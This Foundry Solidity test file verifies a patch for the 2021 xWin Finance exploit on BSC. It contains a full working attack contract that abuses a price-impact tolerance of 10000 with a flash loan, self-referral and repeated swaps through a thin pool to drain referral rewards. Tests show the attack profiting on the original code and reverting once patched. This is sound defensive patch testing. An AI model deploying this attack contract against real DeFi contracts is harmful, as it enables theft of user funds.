// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the xWin Finance exploit (BSC, June 2021).
//
// The fix (patch/fix.diff): the xWinFarm fund's two swap helpers, _swapBNBToTokens and
// _swapTokenToBNB, now start the swap with
//   require(priceImpactTolerance <= 300, "priceImpactTolerance too high");
// so a caller can no longer pass 10000 to turn the swap's minimum output into 0. The
// patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/xWinFarmVaultSingleFile.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-06-xWin_exp --match-path test/xWin_patch.sol -vv

struct TradeParams {
    address xFundAddress;
    uint256 amount;
    uint256 priceImpactTolerance;
    uint256 deadline;
    bool returnInBase;
    address referral;
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNB {
    function withdraw(uint256) external;
    function balanceOf(address) external view returns (uint256);
}

interface IxWinDefi {
    function Subscribe(TradeParams memory _tradeParams) external payable;
    function Redeem(TradeParams memory _tradeParams) external payable;
    function WithdrawReward() external payable;
    function rewardRemaining() external view returns (uint256);
}

interface IBank {
    function flashloan(address receiver, address token, uint256 amount, bytes memory params) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

IxWinDefi constant XWINDEFI = IxWinDefi(0x1Bf7fe7568211ecfF68B6bC7CCAd31eCd8fe8092);
address constant FUND = 0x8f52e0C41164169818C1FB04B263FDC7c1e56088; // xWinFarm PCLP-XWIN, the patched contract
IERC20Min constant XWIN = IERC20Min(0xd88ca08d8eec1E9E09562213Ae83A7853ebB5d28);
IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IBank constant BANK = IBank(0x0cEA0832e9cdBb5D476040D58Ea07ecfbeBB7672);
IPair constant THIN_PAIR = IPair(0x2D74b7DbF2835aCadd8d4eF75B841c01E1a68383);
IPair constant DEEP_PAIR = IPair(0xD4A3Dcf47887636B19eD1b54AAb722Bd620e5fb4);
address payable constant REPAY = payable(0xc78248D676DeBB4597e88071D3d889eCA70E5469);
address constant BNB_TOKEN = 0xbBbBBBBbbBBBbbbBbbBbbbbBBbBbbbbBbBbbBBbB;
uint256 constant FLASH_AMOUNT = 76_000 ether;
uint256 constant DEADLINE = type(uint256).max;

function tradeParams(uint256 amount, uint256 tolerance, address referral) pure returns (TradeParams memory) {
    return TradeParams({
        xFundAddress: FUND,
        amount: amount,
        priceImpactTolerance: tolerance,
        deadline: DEADLINE,
        returnInBase: false,
        referral: referral
    });
}

/// The test's SimpleAccount (the referral that collects the reward).
contract SimpleAccount {
    address private owner;
    uint256 private tolerance;

    constructor(uint256 _tolerance) {
        owner = msg.sender;
        tolerance = _tolerance;
    }

    fallback() external payable {}

    function subscribe() public {
        require(msg.sender == owner, "only owner");
        XWINDEFI.Subscribe{value: 11}(tradeParams(address(this).balance, tolerance, address(0)));
    }

    function withdrawRewards() external {
        require(msg.sender == owner, "only owner");
        XWINDEFI.WithdrawReward();
        XWIN.transfer(owner, XWIN.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/xWin_exp.sol (same calls, same numbers), moved into
/// its own contract so it can run against both versions. `tolerance` is the
/// priceImpactTolerance the attacker passes: 10000 in the real attack.
contract XWinAttacker {
    uint256 private immutable tolerance;

    constructor(uint256 _tolerance) {
        tolerance = _tolerance;
    }

    fallback() external payable {}

    function run() external {
        BANK.flashloan(address(this), BNB_TOKEN, FLASH_AMOUNT, "");
    }

    function executeOperation(address, uint256 amount, uint256 fee, bytes calldata) external {
        require(address(this).balance == FLASH_AMOUNT, "error");
        SimpleAccount account1 = new SimpleAccount(tolerance);
        payable(address(account1)).call{value: 11}("");
        account1.subscribe();
        for (uint256 i = 0; i < 20; i++) {
            uint256 bnbbalance = address(this).balance;
            XWINDEFI.Subscribe{value: bnbbalance}(tradeParams(bnbbalance, tolerance, address(account1)));

            (uint112 reserve0, uint112 reserve1,) = THIN_PAIR.getReserves();
            uint256 xwinbalance = XWIN.balanceOf(address(this));
            uint256 wbnbout = getAmountOut(xwinbalance, reserve1, reserve0);
            XWIN.transfer(address(THIN_PAIR), xwinbalance);
            THIN_PAIR.swap(wbnbout, 0, address(this), "");
            WBNB.withdraw(WBNB.balanceOf(address(this)));
            redeem();
        }

        account1.withdrawRewards();
        uint256 xwinbal = XWIN.balanceOf(address(this));
        (uint112 r0, uint112 r1,) = DEEP_PAIR.getReserves();
        uint256 out = getAmountOut(xwinbal, r1, r0);
        XWIN.transfer(address(DEEP_PAIR), xwinbal);
        DEEP_PAIR.swap(out, 0, address(this), "");

        require(WBNB.balanceOf(address(this)) > fee, "must great than fee");
        WBNB.withdraw(WBNB.balanceOf(address(this)));
        REPAY.call{value: amount + fee}("");
    }

    function redeem() public {
        IERC20Min(FUND).approve(address(XWINDEFI), type(uint256).max);
        uint256 units = IERC20Min(FUND).balanceOf(address(this));
        XWINDEFI.Redeem(tradeParams(units, tolerance, address(0)));
    }

    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * (10_000 - 25);
        return (amountInWithFee * reserveOut) / (reserveIn * 10_000 + amountInWithFee);
    }
}

contract XWinPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8f52e0c41164169818c1fb04b263fdc7c1e56088.hex";
    // The fork state already has code at this test's first CREATE address
    // (CreateCollision), so the attacker is deployed with CREATE2.
    bytes32 constant SALT = keccak256("xWin patch test");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 8_589_725);
        vm.label(FUND, "xWinFarm");
        vm.label(address(XWINDEFI), "xWinDefi");
    }

    function _applyPatch() internal {
        vm.etch(FUND, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack books ~304k XWIN of referral reward and
    /// nets ~842 BNB after repaying the flash loan.
    function test_vulnerable_exploitMintsRewardAndProfits() public {
        uint256 poolBefore = XWIN.balanceOf(address(XWINDEFI));
        uint256 remainingBefore = XWINDEFI.rewardRemaining();
        XWinAttacker attacker = new XWinAttacker{salt: SALT}(10_000);
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker BNB profit", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: XWIN paid out of xWinDefi", poolBefore - XWIN.balanceOf(address(XWINDEFI)), 18);
        emit log_named_decimal_uint("vulnerable: rewardRemaining drop", remainingBefore - XWINDEFI.rewardRemaining(), 18);
        assertGt(address(attacker).balance, 800 ether, "attacker should net > 800 BNB");
        assertGt(poolBefore - XWIN.balanceOf(address(XWINDEFI)), 300_000 ether, "reward pool should lose > 300k XWIN");
    }

    /// Patched: the same attack (tolerance 10000) reverts at the fund's first swap; the
    /// reward pool, rewardRemaining and the thin pool are untouched and nobody profits.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = XWIN.balanceOf(address(XWINDEFI));
        uint256 remainingBefore = XWINDEFI.rewardRemaining();
        (uint112 r0Before, uint112 r1Before,) = THIN_PAIR.getReserves();
        XWinAttacker attacker = new XWinAttacker{salt: SALT}(10_000);

        vm.expectRevert(bytes("priceImpactTolerance too high"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = THIN_PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker BNB", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: xWinDefi XWIN balance", XWIN.balanceOf(address(XWINDEFI)), 18);
        assertEq(address(attacker).balance, 0, "no BNB for the attacker");
        assertEq(XWIN.balanceOf(address(attacker)), 0, "no XWIN for the attacker");
        assertEq(XWIN.balanceOf(address(XWINDEFI)), poolBefore, "reward pool intact");
        assertEq(XWINDEFI.rewardRemaining(), remainingBefore, "no reward paid");
        assertEq(r0After, r0Before, "thin pool WBNB unchanged");
        assertEq(r1After, r1Before, "thin pool XWIN unchanged");
    }

    /// Patched: the attacker cannot route around the cap by passing an allowed tolerance.
    /// With 3% the 38,000-BNB half-swap into the 1.4-WBNB pool misses its minimum output
    /// and PancakeSwap reverts, so the inflated deposit is never booked.
    function test_patched_allowedToleranceStillBlocksTheThinPoolDeposit() public {
        _applyPatch();
        uint256 poolBefore = XWIN.balanceOf(address(XWINDEFI));
        XWinAttacker attacker = new XWinAttacker{salt: SALT}(300);

        vm.expectRevert(bytes("PancakeRouter: INSUFFICIENT_OUTPUT_AMOUNT"));
        attacker.run();

        assertEq(XWIN.balanceOf(address(XWINDEFI)), poolBefore, "reward pool intact");
        assertEq(address(attacker).balance, 0, "no BNB for the attacker");
    }

    /// Patched: an honest small deposit with a normal tolerance still subscribes and
    /// redeems; only tolerances above 3% are refused.
    function test_patched_subscribeAndRedeemStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 deposit = 0.01 ether;
        vm.deal(alice, 1 ether);

        vm.startPrank(alice);
        vm.expectRevert(bytes("priceImpactTolerance too high"));
        XWINDEFI.Subscribe{value: deposit}(tradeParams(deposit, 301, address(0)));

        uint256 bnbBefore = alice.balance;
        XWINDEFI.Subscribe{value: deposit}(tradeParams(deposit, 300, address(0)));
        uint256 units = IERC20Min(FUND).balanceOf(alice);
        emit log_named_uint("fund units minted to alice", units);
        assertGt(units, 0, "alice got fund units");

        IERC20Min(FUND).approve(address(XWINDEFI), units);
        XWINDEFI.Redeem(tradeParams(units, 300, address(0)));
        vm.stopPrank();

        uint256 spent = bnbBefore - alice.balance;
        emit log_named_decimal_uint("alice net BNB cost of the round trip", spent, 18);
        assertEq(IERC20Min(FUND).balanceOf(alice), 0, "units burned");
        assertLt(spent, deposit / 10, "alice gets back > 90% of her deposit");
    }
}
